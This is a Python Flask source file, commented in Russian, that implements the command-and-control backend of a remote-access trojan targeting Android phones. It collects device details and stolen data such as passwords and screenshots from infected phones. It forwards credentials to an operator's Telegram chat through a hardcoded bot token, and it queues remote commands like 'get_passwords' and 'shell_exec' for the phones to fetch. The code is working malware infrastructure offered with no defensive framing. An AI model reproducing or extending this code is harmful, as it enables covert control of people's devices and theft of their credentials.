from flask import Flask, request, jsonify
import threading
import time
import requests  # Для Telegram API (если нужно отправлять команды через бота напрямую)

app = Flask(__name__)

# --- КОНФИГУРАЦИЯ TELEGRAM БОТА ---
BOT_TOKEN = "8755373179:AAFXP_c8-0UF-nETprGOsW2Pute-oV2Q2iA"
ADMIN_CHAT_ID = "736243866"

# --- ХРАНИЛИЩЕ ДАННЫХ И КОМАНД В ПАМЯТИ ---
devices_info = {}       # {device_id: {"name": "...", "ip": "..."}}
pending_commands = {}   # {device_id: [{"command": "...", "args": "..."}]}

# Функция для отправки сообщения в Telegram (опционально, если бот должен отвечать)
def send_telegram_message(chat_id, text):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    payload = {"chat_id": chat_id, "text": text}
    try:
        requests.post(url, json=payload)
    except Exception as e:
        print(f"Telegram Error: {e}")

# --- ЭНДПОИНТ 1: WEBHOOK (ПРИЕМ ДАННЫХ ОТ ТЕЛЕФОНА) ---
@app.route('/webhook', methods=['POST'])
def webhook():
    data = request.json
    
    if not data or 'device_id' not in data:
        return jsonify({"status": "error", "msg": "No device_id"}), 400

    dev_id = data['device_id']
    
    # Сохраняем информацию об устройстве при первом подключении или обновлении
    if data.get('type') == 'info':
        devices_info[dev_id] = {
            "name": data.get("name", "Unknown"),
            "ip_address": data.get("ip_address", "N/A"),
            "android_version": data.get("android_version", "N/A")
        }
        print(f"[INFO] Device connected: {devices_info[dev_id]['name']} ({dev_id})")
        
    # Если пришли данные (пароли, скриншоты и т.д.)
    elif 'data_type' in data:
        dtype = data['data_type']
        payload_data = {k:v for k,v in data.items() if k not in ['device_id', 'data_type']}
        
        print(f"[DATA] Received '{dtype}' from {dev_id}")
        
        # Пример: если это креды, отправляем их админу в Telegram (если ID указан)
        if dtype == "creds" and ADMIN_CHAT_ID:
            msg = f"*Новые данные с устройства:*\n{payload_data}"
            send_telegram_message(ADMIN_CHAT_ID, msg)

    return jsonify({"status": "ok"})

# --- ЭНДПОИНТ 2: POLL (ОПРОС КОМАНД ТЕЛЕФОНОМ) ---
@app.route('/poll/<device_id>', methods=['GET'])
def poll(device_id):
    # Проверяем, есть ли команды для этого устройства
    if device_id in pending_commands and len(pending_commands[device_id]) > 0:
        cmd = pending_commands[device_id].pop(0) # Берем первую команду из очереди
        
        print(f"[CMD] Sending command '{cmd['command']}' to {device_id}")
        
        return jsonify({
            "status": "ok", 
            "has_command": True, 
            "command": cmd.get("command"), 
            "args": cmd.get("args")
        })
    
    # Команд нет
    return jsonify({"status": "ok", "has_command": False})

# --- ЭНДПОИНТ 3: TELEGRAM BOT WEBHOOK (ОПЦИОНАЛЬНО) ИЛИ ПРОСТО КОМАНДА ЧЕРЕЗ API ---
@app.route('/send_command', methods=['POST'])
def send_command():
    # Этот эндпоинт можно вызывать из Telegram бота или вручную для отправки команды на телефон
    data = request.json
    
    dev_id = data.get('device_id')
    command_type = data.get('command_type') # Например: "get_passwords", "shell_exec"
    args = data.get("args")

    if not dev_id or not command_type:
        return jsonify({"status": "error"}), 400
        
    if dev_id in pending_commands:
        pending_commands[dev_id].append({
            "command": command_type, 
            "args": args
        })
    else:
        # Если устройство еще не было в списке команд, создаем очередь (но оно должно быть подключено)
        pending_commands[dev_id] = [{
            "command": command_type, 
            "args": args
        }]

    return jsonify({"status": "queued"})


if __name__ == '__main__':
    print("Starting RAT Backend Server on port 5000...")
    app.run(host='0.0.0.0', port=5000, debug=True)
